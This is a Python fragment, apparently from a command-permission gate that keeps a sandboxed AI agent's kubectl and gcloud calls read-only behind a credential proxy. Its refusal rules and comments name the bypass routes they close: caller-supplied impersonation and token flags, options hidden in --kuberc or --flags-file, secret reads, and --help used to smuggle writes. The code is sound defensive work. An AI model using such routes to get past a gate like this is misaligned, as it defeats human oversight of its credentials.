    if impersonation_flag:
        return _flag_refusal(
            argv,
            "identity.caller-supplied-impersonation",
            "Impersonation is set by the credential proxy, not by the caller.",
            "Remove --as, --as-group, --as-uid, --as-user-extra and --impersonate-service-account.",
            impersonation_flag,
        )

    if argv[0] == "kubectl":
        # Ordered before the identity check, the same way gcloud checks
        # --flags-file before _GCLOUD_IDENTITY_FLAGS: the refusal a caller sees
        # should name the file-of-flags problem rather than the identity one it
        # happens to be a vehicle for.
        kuberc_flag = _kubectl_has_kuberc(argv)
        if kuberc_flag:
            return _flag_refusal(
                argv,
                "kubernetes.kuberc-forbidden",
                "--kuberc reads options from a file under the agent's control, "
                "including impersonation defaults that never appear in the "
                "command line. We cannot read that file without a race "
                "condition, so we refuse it outright.",
                "",
                kuberc_flag,
            )

        identity_flag = _kubectl_refuses_identity_change(argv)
        if identity_flag:
            return _flag_refusal(
                argv,
                "kubernetes.identity-change-forbidden",
                "Identity and API server address belong to the broker.",
                "Remove --server, --token, --user, --client-certificate, "
                "--insecure-skip-tls-verify and the other credential flags to "
                "use the cluster and identity the proxy configured.",
                identity_flag,
            )

        file_write_flag = _kubectl_refuses_file_write(argv)
        if file_write_flag:
            return _flag_refusal(
                argv,
                "kubernetes.file-write-forbidden",
                "--profile, --profile-output, --cache-dir and --output-directory "
                "write to a path of the caller's choosing inside the credential "
                "sidecar.",
                "Remove them.",
                file_write_flag,
            )

        verb, unknown_flag = _kubectl_verb_and_flag_as_written(argv)
        if verb is None:
            return Decision(
                allowed=False,
                rule_id="kubernetes.unreadable-command",
                message="Could not identify a kubectl verb, so the command was refused.",
                offending_flag=unknown_flag,
            )
        # Not `verb in KUBECTL_REFUSED_SUBCOMMANDS`: a flag between the two
        # words stops the walk at the first, and kubectl runs the second.
        refused_subcommand = _kubectl_refused_subcommand(argv)
        if refused_subcommand is not None:
            return Decision(
                allowed=False,
                rule_id=KUBERNETES_READ_ONLY_RULE,
                message=_KUBECTL_READ_ONLY_MESSAGE,
                verb_tuple=refused_subcommand,
            )
        if verb in KUBECTL_READ_VERBS or verb[:1] in KUBECTL_READ_VERBS:
            # A read verb's `--raw` is the one target the verb table cannot
            # see; a write's is refused with the write, below.
            raw_refusal = _kubectl_raw_refusal(argv, verb)
            if raw_refusal is not None:
                return raw_refusal
            secret_refusal = _kubectl_secret_read_refusal(argv, verb)
            return _ALLOWED if secret_refusal is None else secret_refusal
        return Decision(
            allowed=False,
            rule_id=KUBERNETES_READ_ONLY_RULE,
            message=_KUBECTL_READ_ONLY_MESSAGE,
            verb_tuple=verb,
        )

    if argv[0] == "gcloud":
        flags_file = _gcloud_has_flags_file(argv)
        if flags_file:
            return _flag_refusal(
                argv,
                "gcp.flags-file-forbidden",
                "--flags-file reads from a file under the agent's control. "
                "We cannot read that file without a race condition, so we refuse "
                "it outright.",
                "Expand flags manually instead of using a file.",
                flags_file,
            )

        identity_flag = _gcloud_refuses_identity_change(argv)
        if identity_flag:
            return _flag_refusal(
                argv,
                "gcp.identity-change-forbidden",
                "Identity belongs to the broker.",
                "Remove --access-token-file, --configuration, --account and the "
                "other identity flags to use the default identity.",
                identity_flag,
            )

        write_flag = _gcloud_writes_a_file(argv)
        if write_flag:
            return _flag_refusal(
                argv,
                "gcp.file-write-forbidden",
                "--output-path and --log-http-log-file write a file inside "
                "the credential proxy's own container, not the agent "
                "workspace.",
                "Drop the flag; where the command offers the same content on "
                "standard output, redirect that instead.",
                write_flag,
            )

        words, unknown_flag = _gcloud_words_and_flag(argv)
        retry_refused = None
        if words is None:
            # The retry the generic refusal below invites would be refused too
            # (#2979): every flagless reading is refused, or, where a reading
            # cannot be judged, the words before the flag already rule out a read.
            from_readings = _gcloud_unknown_flag_write(argv) if readings else None
            retry_refused = from_readings if from_readings is not None else _gcloud_prefix_write(argv)
        if retry_refused:
            help_clause = (
                " For its synopsis only, --help with no other flags is allowed."
                if _gcloud_help_escape_for_every_reading(argv) else ""
            )
            return Decision(
                allowed=False,
                rule_id="gcp.unreadable-command",
                message=(
                    _UNREADABLE_WRITE_LEAD
                    + " "
                    + _STILL_REFUSED
                    + " "
                    + _GCLOUD_READ_ONLY_MESSAGE
                    + help_clause
                ),
                # No verb: on a two-word surface the third word would be
                # the caller's positional (`projects delete acme-prod`).
                offending_flag=unknown_flag,
            )
        if words is None:
            return Decision(
                allowed=False,
                rule_id="gcp.unreadable-command",
                # Unlike the kubectl walker, this one is strict past the command
                # path as well, so the flag named here is usually
                # command-specific rather than global -- `--enable-autoupgrade`
                # and `--maintenance-window-start` reach this branch. Saying
                # "global flag" sent readers looking for a gcloud release note
                # that does not exist, and an agent repeating the advice into a
                # report tells a customer something untrue. A flag on a command
                # whose every flagless retry is refused takes the variant above
                # instead (#2979); this branch is what is left, where a retry
                # without the flag may be allowed.
                message=(
                    "gcloud used a flag whose arity is unknown to this module, so the "
                    "command path cannot be read. Re-run without the flag: if the "
                    "command is refused anyway it is not a read this gate allows, and "
                    "if it succeeds, ask your infrastructure team to teach this module "
                    "the flag's arity."
                ),
                offending_flag=unknown_flag,
            )

        # After the words parse, so an unknown flag is still refused, and after
        # the three guards above, so --help cannot smuggle a file write or an
        # identity change past them. `_gcloud_surface` rather than `words[0]`:
        # bare `gcloud --help` parses to no words at all and is the one form of
        # this that is unambiguously a documentation request, and a release
        # track otherwise stands where the surface should be.
        if _gcloud_asks_for_help(argv) and _gcloud_surface(words) not in _NO_HELP_ESCAPE_SURFACES:
            return _ALLOWED

        if tuple(words[:2]) == _ASSET_SEARCH_VERB and _asset_search_type(argv) != _ASSET_SEARCH_REQUIRED_TYPE:
            return Decision(
                allowed=False,
                rule_id="gcp.asset-type-required",
                message=(
                    "asset search-all-resources is allowed for one asset type only: pass "
                    f"{_ASSET_SEARCH_TYPE_FLAG}={_ASSET_SEARCH_REQUIRED_TYPE}. The Cluster Agent "
                    "reconcile reads GKE clusters through it; every other type in the asset "
                    "index stays closed to the sandbox."
                ),
                offending_flag=_ASSET_SEARCH_TYPE_FLAG,
            )

        if (
            tuple(words[: len(_RECOMMENDER_RECOMMENDATIONS_LIST_VERB)]) == _RECOMMENDER_RECOMMENDATIONS_LIST_VERB
            and _gcloud_single_flag_value(argv, _RECOMMENDER_FLAG) not in RECOMMENDER_ALLOWED_RECOMMENDERS
        ):
            allowed = ", ".join(sorted(RECOMMENDER_ALLOWED_RECOMMENDERS))
            return Decision(
                allowed=False,
                rule_id=_RECOMMENDER_TYPE_REQUIRED_RULE,
                message=(
                    "recommender recommendations list is restricted to the audit recommenders: pass "
                    f"one {_RECOMMENDER_FLAG} value from {{{allowed}}}. Every other recommender stays "
                    "closed to the sandbox."
                ),
                offending_flag=_RECOMMENDER_FLAG,
            )

        if (
            tuple(words[: len(_RECOMMENDER_INSIGHTS_LIST_VERB)]) == _RECOMMENDER_INSIGHTS_LIST_VERB
            and _gcloud_single_flag_value(argv, _INSIGHT_TYPE_FLAG) not in RECOMMENDER_ALLOWED_INSIGHT_TYPES
        ):
            allowed = ", ".join(sorted(RECOMMENDER_ALLOWED_INSIGHT_TYPES))
            return Decision(
                allowed=False,
                rule_id=_INSIGHT_TYPE_REQUIRED_RULE,
                message=(
                    "recommender insights list is restricted to the upgrade-readiness insight type: pass "
                    f"one {_INSIGHT_TYPE_FLAG} value from {{{allowed}}}. Every other insight type stays "
                    "closed to the sandbox."
                ),
                offending_flag=_INSIGHT_TYPE_FLAG,
            )

        if tuple(words[: len(_QUOTA_LIST_VERB)]) == _QUOTA_LIST_VERB:
            if _gcloud_single_flag_value(argv, _QUOTA_SERVICE_FLAG) not in QUOTA_LIST_ALLOWED_SERVICES:
                allowed = ", ".join(sorted(QUOTA_LIST_ALLOWED_SERVICES))
                return Decision(
                    allowed=False,
                    rule_id=_QUOTA_SERVICE_RULE,
                    message=(
                        "alpha services quota list is restricted to the capacity reads: pass one "
                        f"{_QUOTA_SERVICE_FLAG} value from {{{allowed}}}."
                    ),
                    offending_flag=_QUOTA_SERVICE_FLAG,
                )
            consumer = _gcloud_single_flag_value(argv, _QUOTA_CONSUMER_FLAG)
            if consumer is None or not QUOTA_PROJECT_CONSUMER_RE.match(consumer):
                return Decision(
                    allowed=False,
                    rule_id=_QUOTA_CONSUMER_RULE,
                    message=(
                        "alpha services quota list reads one project's quotas: pass one "
                        f"{_QUOTA_CONSUMER_FLAG}=projects/<project-id>. A folder or organization "
                        "consumer is a scope above a project and stays closed to the sandbox."
                    ),
                    offending_flag=_QUOTA_CONSUMER_FLAG,
                )

        if not _gcloud_is_read_only(words):
            nearest = _nearest_gcloud_read(words)
            return Decision(
                allowed=False,
                rule_id="gcp.read-only",
                message=_GCLOUD_READ_ONLY_MESSAGE
                + (_NEAREST_READ_HINT.format(command=nearest) if nearest else ""),
                verb_tuple=_gcloud_verb_tuple(words),
            )

        # Only on a command the lines above found to be an allowed read, so a write keeps its own
        # refusal.
        if (
            _gcloud_names_flag(argv, _QUOTA_CONSUMER_FLAG)
            and tuple(words[: len(_QUOTA_LIST_VERB)]) != _QUOTA_LIST_VERB
        ):
            return Decision(
                allowed=False,
                rule_id=_QUOTA_CONSUMER_RULE,
                message=f"{_QUOTA_CONSUMER_FLAG} selects a quota consumer and is allowed on `gcloud alpha services quota list` only.",
                offending_flag=_QUOTA_CONSUMER_FLAG,
            )
        if (
            _gcloud_names_flag(argv, _BILLING_ACCOUNT_FLAG)
            and tuple(words[: len(_BILLING_ACCOUNT_VERB)]) != _BILLING_ACCOUNT_VERB
        ):
            return _flag_refusal(
                argv,
                _BILLING_ACCOUNT_RULE_ID,
                _BILLING_ACCOUNT_REASON,
                _BILLING_ACCOUNT_REMOVAL,
                _BILLING_ACCOUNT_FLAG,
            )
        return _ALLOWED

    return _ALLOWED
